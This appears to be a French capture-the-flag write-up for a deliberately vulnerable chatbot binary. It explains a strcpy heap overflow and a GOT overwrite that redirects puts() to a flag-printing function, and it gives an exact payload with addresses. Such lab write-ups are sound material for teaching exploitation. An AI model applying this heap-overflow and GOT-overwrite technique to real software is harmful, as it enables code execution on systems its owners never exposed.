chatbot preprod sur le port 55555
prerequis : avoir fait H34pfun pour que le chatbot preprod soit lance

on lui demande son code source et la commande "let me hack you" appelle try_to_hack_me()

dans try_to_hack_me :
  d1 = malloc(sizeof(struct data));    // struct data { char *secret; }
  d1->secret = malloc(163);
  d2 = malloc(sizeof(struct data));
  d2->secret = malloc(46);

  l'input est split sur '$'
  strcpy(d1->secret, input + 16);     // premiere partie apres "let me hack you "
  strcpy(d2->secret, input + pos + 1); // deuxieme partie apres '$'

strcpy sans limite -> heap buffer overflow sur d1->secret (163 bytes)
en debordant on ecrase les metadonnees du heap puis d2->secret (le pointeur)

GOT overwrite :
  on ecrase d2->secret avec l'adresse de puts@GOT (0x0804c03c)
  puis strcpy(d2->secret, ...) ecrit a cette adresse
  on remplace puts@GOT par l'adresse de spawn_alpha (0x080494e1)

quand puts() est appele ensuite dans le code, ca execute spawn_alpha() a la place
spawn_alpha() affiche le flag et lance le chatbot arcade sur le port 54321

payload: "let me hack you " + 'A'*176 + pack('<I', 0x0804c03c) + '$' + pack('<I', 0x080494e1)
  - 176 'A' pour deborder d1->secret et atteindre d2->secret
  - 0x0804c03c = puts@GOT
  - 0x080494e1 = adresse de spawn_alpha

compile avec -fno-pie -no-pie -m32 -> adresses fixes, GOT writable
